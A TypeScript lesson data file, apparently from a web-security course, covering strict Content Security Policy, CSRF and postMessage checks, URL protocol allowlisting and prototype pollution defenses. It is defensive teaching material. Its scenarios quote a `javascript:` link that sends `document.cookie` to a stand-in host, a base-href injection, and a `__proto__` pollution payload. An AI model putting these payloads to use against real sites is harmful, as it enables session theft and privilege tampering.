import type { ConceptLesson } from '../../types/schema';

export const CH14B_LESSONS: ConceptLesson[] = [
  {
    id: 'LES-14-02',
    chapterId: 'CH14',
    order: 2,
    title: 'Strict Content Security Policy (CSP3), Nonces & Trusted Types',
    tier: 'intermediate',
    classification: 'core',
    readingMinutes: 5,
    standardsTags: ['W3C', 'Community Pattern'],
    prerequisites: ['LES-14-01'],
    openingProblem: {
      scenario: 'A site adds `<meta http-equiv="Content-Security-Policy" content="default-src \'self\'; script-src \'self\' \'unsafe-inline\'">` thinking it is protected — then fails a security audit immediately.',
      question: 'Why does adding `\'unsafe-inline\'` to `script-src` neutralize almost the entire XSS protection of CSP?',
      reveal: 'XSS attackers inject inline `<script>` or `onerror="..."` handlers! Allowing `\'unsafe-inline\'` tells the browser to execute injected inline scripts right alongside your own code.',
    },
    whatItIs: '**Content Security Policy (CSP)** is an HTTP response header instructing the browser strictly *which* script, style, image, font, iframe, and API origins are permitted to load and execute. **Trusted Types** (`require-trusted-types-for \'script\'`) adds an even tighter sink guard: raw strings passed to `innerHTML`, `eval`, or `script.src` throw `TypeError` automatically unless minted by a reviewed policy!',
    whyItExists: 'Even if a developer accidentally introduces one DOM XSS sink during a rushed release, a strict CSP blocks the attacker’s payload from loading external beacons or running inline code.',
    internals: 'Note some critical CSP directives (`frame-ancestors`, `report-to`, `sandbox`) work **ONLY via HTTP response headers** — they are silently ignored inside HTML `<meta>` tags! Deploy new policies using `Content-Security-Policy-Report-Only` first to catch false positives safely before enforcing.',
    examples: [
      {
        id: 'EX-L14-02-A',
        label: 'Strict Zero-Unsafe Static App CSP Header',
        role: 'reference',
        language: 'text',
        runtimeLabel: 'HTTP Security Header (Trace Pattern)',
        verification: 'spec_reasoned_browser',
        code: `Content-Security-Policy:
  default-src 'self';
  script-src 'self';
  style-src 'self';
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'none';
  form-action 'self';`,
        caption: 'No `unsafe-inline`, no `unsafe-eval`, no third-party CDNs — exact baseline Trace enforces in `public/_headers` and `vercel.json`!',
        annotations: [
          { line: 3, note: 'Allows scripts strictly from your own origin static files.' },
          { line: 6, note: '`base-uri \'none\'` blocks attackers injecting `<base href="https://evil.test/">` to hijack relative scripts.' },
          { line: 7, note: '`frame-ancestors \'none\'` prevents clickjacking (must be sent as HTTP header, not `<meta>`!).' },
        ],
      },
      {
        id: 'EX-L14-02-B',
        label: 'Why CSP Never Replaces Safe DOM Coding',
        role: 'minimal',
        language: 'text',
        runtimeLabel: 'Defense in Depth',
        verification: 'spec_reasoned_browser',
        code: `Layer 1: createElement + textContent (eliminates injection at source)
Layer 2: Protocol-allowlisted URLs (blocks javascript: links)
Layer 3: Strict CSP HTTP header + Trusted Types (catches mistakes!)
Layer 4: HttpOnly; Secure; SameSite cookies (limits blast radius)`,
        caption: 'CSP is a seat belt, NOT a license to drive blindly with `innerHTML`!',
        annotations: [
          { line: 1, note: 'Fix sinks first; rely on CSP as your independent second wall.' },
        ],
      },
    ],
    whenToUse: ['Every production web app: deliver strict CSP via HTTP response headers alongside safe DOM APIs.'],
    whenNotToUse: ['Never "fix" a CSP violation by slapping `\'unsafe-inline\'` or `\'unsafe-eval\'` onto `script-src` — refactor inline handlers into `addEventListener` external modules!'],
    alternatives: [{ name: 'Per-request cryptographic nonces (`\'nonce-...\'`) + `\'strict-dynamic\'`', tradeoffs: 'Used by dynamic SSR apps needing legitimate inline hydration bootstrap scripts.' }],
    commonMistakes: ['Relying only on `<meta>` CSP and forgetting `frame-ancestors` is ignored there.', 'Allowlisting broad CDNs (`https://cdn.example`) where attackers can host JSONP gadgets!'],
    edgeCases: ['Trusted Types adoption varies slightly across older browsers — ship `Report-Only` and verify real-browser behavior before blocking.'],
    realWorldUse: 'Trace enforces strict CSP via `scripts/validate-content.mjs`, `public/_headers`, `vercel.json`, `public/.htaccess`, and `deploy/nginx-security-headers.conf.example`.',
    revisionSummary: ['Avoid `\'unsafe-inline\'` and `\'unsafe-eval\'` in `script-src`.', 'Send `frame-ancestors` & CSP via HTTP response headers, not just `<meta>`.', 'Pair safe DOM APIs + CSP + Trusted Types + `HttpOnly` cookies.'],
    linkedQuestionIds: [],
    sources: ['SRC-OWASP-DOMXSS', 'SRC-W3C', 'SRC-MDN'],
  },
  {
    id: 'LES-14-03',
    chapterId: 'CH14',
    order: 3,
    title: 'CSRF, Clickjacking & Cross-Origin `postMessage` Defenses',
    tier: 'intermediate',
    classification: 'core',
    readingMinutes: 5,
    standardsTags: ['W3C', 'WHATWG'],
    prerequisites: ['LES-14-01'],
    openingProblem: {
      scenario: 'A banking widget listens for iframe events via `window.addEventListener("message", (e) => updateBalance(e.data.amount))` without checking `e.origin` — allowing any attacker popup tab to forge fake messages!',
      question: 'Why must every `message` listener verify BOTH `event.origin` AND `event.source`?',
      reveal: 'Any window or iframe anywhere on the web can call `target.postMessage(payload, "*")`! Without exact `event.origin === "https://trusted.example"` equality and payload validation, strangers can command your app.',
    },
    whatItIs: 'Three browser-boundary attacks share one root cause — trusting ambient cross-origin requests/messages: **CSRF** (evil site tricks browser into sending your cookies to a bank), **Clickjacking** (evil site overlays an invisible iframe over a decoy button), and **Insecure `postMessage`** (accepting forged cross-window messages).',
    whyItExists: 'Cookies attach automatically on cross-site requests by historical web design — modern defenses make intent explicit and unforgeable.',
    internals: 'Layer `SameSite=Lax` (or `Strict`) cookies + server-verified anti-CSRF tokens (never use `GET` for state mutations!). Block framing via CSP `frame-ancestors \'none\'` (`X-Frame-Options: DENY` for legacy). For `postMessage`, check both exact `event.origin` and the expected `event.source`, then validate the payload; never use `.includes()` for origin trust!',
    examples: [
      {
        id: 'EX-L14-03-A',
        label: 'Safe Exact-Origin postMessage Receiver',
        role: 'reference',
        language: 'js',
        runtimeLabel: 'Browser MessageEvent (illustrative)',
        verification: 'spec_reasoned_browser',
        code: `const TRUSTED_ORIGIN = 'https://pay.example';
const TRUSTED_SOURCE = window.frames['payments'];

window.addEventListener('message', (event) => {
  if (event.origin !== TRUSTED_ORIGIN || event.source !== TRUSTED_SOURCE) return;
  if (event.data?.kind !== 'PAID' || typeof event.data.id !== 'string') return;
  console.log(event.data.id);
});`,
        caption: 'Check both the exact origin and the expected source window, then validate the payload. An origin alone does not prove which window sent the message.',
        annotations: [
          { line: 2, note: 'The expected source is the specific payment WindowProxy, not just any window on the web.' },
          { line: 5, note: 'Exact origin equality rejects lookalike hosts and includes scheme + host + non-default port.' },
          { line: 5, note: 'Source equality prevents a different window at the same origin from spoofing the message.' },
          { line: 6, note: 'Validate payload shape and types defensively before acting.' },
        ],
      },
      {
        id: 'EX-L14-03-B',
        label: 'Secure Session Cookie Flags Overview',
        role: 'minimal',
        language: 'text',
        runtimeLabel: 'HTTP Cookie Header',
        verification: 'spec_reasoned_browser',
        code: `Set-Cookie: __Host-sid=<opaque>; Path=/; Secure; HttpOnly; SameSite=Lax`,
        caption: '`__Host-` prevents cookie tossing from sibling subdomains (`blog.example` cannot overwrite `app.example`!).',
        annotations: [
          { line: 1, note: 'Requires `Secure`, `Path=/`, and NO `Domain` attribute — locked tightly to this exact origin.' },
        ],
      },
    ],
    whenToUse: ['Every cookie-authenticated app, every `postMessage` bridge, and every payment/account settings page.'],
    whenNotToUse: ['Never use `GET /api/delete?id=5` (link prefetchers and `<img>` CSRF can trigger it!).'],
    alternatives: [{ name: 'Explicit `Authorization: Bearer` headers (non-cookie)', tradeoffs: 'Not sent automatically on cross-site forms (naturally CSRF-resistant), though storing tokens safely against XSS requires extra care (keep in memory, not `localStorage`!).' }],
    commonMistakes: ['Calling `otherWin.postMessage(secret, "*")` — broadcasts secrets to whoever happens to occupy that frame!', 'Checking `origin.includes("pay.example")` instead of `origin === "https://pay.example"`.'],
    edgeCases: ['Sandboxed iframes send `event.origin === "null"` — NEVER allowlist `"null"` as a trusted origin!'],
    realWorldUse: 'Hosted payment fields (ST-13), OAuth popups, and Trace’s own `frame-ancestors \'none\'` headers.',
    revisionSummary: ['Check `event.origin === EXACT_ORIGIN` + `event.source` + payload schema.', 'Stop CSRF with `SameSite=Lax`, zero mutating `GET`s, and anti-CSRF tokens.', 'Stop clickjacking with HTTP `frame-ancestors \'none\'`.'],
    linkedQuestionIds: [],
    sources: ['SRC-OWASP-DOMXSS', 'SRC-WHATWG-HTML', 'SRC-MDN'],
  },
  {
    id: 'LES-14-04',
    chapterId: 'CH14',
    order: 4,
    title: 'URL Protocol Allowlisting, Prototype Pollution & Supply-Chain Hygiene',
    tier: 'intermediate',
    classification: 'core',
    readingMinutes: 5,
    standardsTags: ['ECMA-262', 'WHATWG'],
    prerequisites: ['LES-14-01'],
    openingProblem: {
      scenario: 'A profile card renders user-submitted website links with `a.setAttribute("href", user.website)`. An attacker submits `"javascript:fetch(\'https://evil.test?c=\'+document.cookie)"` — stealing sessions on click even though zero `innerHTML` exists!',
      question: 'How can DOM XSS happen even when you strictly avoid `innerHTML` and `eval`?',
      reveal: 'Assigning untrusted strings directly to **`href`**, **`src`**, or **`location.assign()`** executes `javascript:` (and risky `data:`) URIs when clicked! Always parse with `new URL()` and allowlist exact safe protocols.',
    },
    whatItIs: 'Three sneaky JavaScript vulnerabilities survive clean `textContent` habits: (1) **Dangerous URL schemes** (`javascript:`, `vbscript:`, `data:text/html`), (2) **Prototype pollution** (`merge(obj, JSON.parse(\'{"__proto__":{"isAdmin":true}}\'))`), and (3) **Supply-chain risk** from unvetted bloated npm dependencies.',
    whyItExists: 'Real attacks target whichever seam you forgot to check — safe links, safe object merges, and minimal audited dependencies close the remaining gaps.',
    internals: 'Parsing inside `try { new URL(raw, base) } catch` normalizes sneaky leading whitespace, mixed casing (`JaVaScRiPt:`), and control characters before comparing `parsed.protocol`. Also guard dynamic property writes against `__proto__`, `constructor`, and `prototype` — or prefer `Map`!',
    examples: [
      {
        id: 'EX-L14-04-A',
        label: 'Strict Safe URL Protocol Allowlist Helper',
        role: 'reference',
        language: 'js',
        runtimeLabel: 'Node v22',
        verification: 'verified_node_v22',
        code: `const SAFE_PROTOCOLS = new Set(['https:', 'http:']);
function sanitizeUrl(raw) {
  try {
    const parsed = new URL(raw, 'https://trace.example');
    return SAFE_PROTOCOLS.has(parsed.protocol) ? parsed.href : null;
  } catch {
    return null;
  }
}
console.log(sanitizeUrl('JaVaScRiPt:alert(1)'), sanitizeUrl('https://developer.mozilla.org/'));`,
        expectedOutput: 'null https://developer.mozilla.org/',
        caption: '`new URL()` normalizes casing and whitespace automatically before checking the explicit `Set` allowlist!',
        annotations: [
          { line: 4, note: 'Check `parsed.protocol` strictly against `https:` / `http:` (add `mailto:` only where expected).' },
        ],
      },
      {
        id: 'EX-L14-04-B',
        label: 'Blocking Prototype Pollution Keys in Dynamic Merges',
        role: 'realistic',
        language: 'js',
        runtimeLabel: 'Node v22',
        verification: 'verified_node_v22',
        code: `const BLOCKED = new Set(['__proto__', 'constructor', 'prototype']);
function safeAssign(target, entries) {
  for (const [k, v] of entries) {
    if (!BLOCKED.has(k)) target[k] = v;
  }
  return target;
}
const clean = safeAssign(Object.create(null), Object.entries(JSON.parse('{"role":"user","__proto__":{"admin":true}}')));
console.log(clean.role, ({}).admin);`,
        expectedOutput: 'user undefined',
        caption: 'Filtering forbidden keys + writing into `Object.create(null)` (or `Map`) shuts prototype pollution down completely.',
        annotations: [
          { line: 8, note: '`Object.prototype` stays untouched — `({}).admin` remains `undefined`!' },
        ],
      },
    ],
    whenToUse: ['Whenever assigning user-controlled URLs to `<a href>`/`<img src>`, merging external JSON objects, or adding any npm package.'],
    whenNotToUse: ['Never invent regex blacklists like `!/javascript/i.test(url)` (trivial to bypass with tabs/entities!).'],
    alternatives: [{ name: '`Map` + zero-runtime-dependency architecture', tradeoffs: 'Trace ships **0 runtime npm dependencies**, shrinking supply-chain attack surface dramatically!' }],
    commonMistakes: ['Setting `target="_blank"` on external user links without checking protocol first (note modern browsers auto-imply `rel="noopener"`, adding explicit `noopener noreferrer` remains good practice).'],
    edgeCases: ['Relative links like `"/docs"` resolve safely against your origin when passing `base` to `new URL(raw, base)` — pass a same-origin base explicitly if you allow relative paths!'],
    realWorldUse: 'GitHub query parser (ST-06), form safe draft builder (ST-08), chat link previews (ST-05), Trace `npm audit = 0` hygiene.',
    revisionSummary: ['Parse dynamic URLs with `new URL()` + an explicit protocol allowlist.', 'Use `Map`, a null-prototype object, or a validated schema for external dictionaries.', 'Minimize dependencies and run `npm audit` continuously.'],
    linkedQuestionIds: [],
    sources: ['SRC-OWASP-DOMXSS', 'SRC-ECMA262', 'SRC-MDN'],
  },
];
